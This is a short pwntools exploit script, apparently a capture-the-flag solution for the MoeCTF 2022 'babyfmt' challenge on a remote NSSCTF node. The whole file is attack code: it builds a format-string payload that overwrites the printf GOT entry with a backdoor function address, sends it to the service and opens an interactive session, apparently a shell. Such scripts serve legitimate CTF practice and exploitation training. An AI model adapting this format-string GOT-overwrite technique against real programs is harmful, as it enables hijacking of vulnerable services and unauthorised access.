from pwn import *

context(arch = 'i386', os = 'linux', log_level = 'debug')
p = remote('node5.anna.nssctf.cn','27431')
elf = ELF('E:\ctf\pwn\[MoeCTF 2022]babyfmt\pwn')

# printf_got = 0x804A074
backdoor = 0x804859B
printf_got = elf.got['printf']

payload = fmtstr_payload(11, {printf_got: backdoor})

p.send(payload)
p.interactive()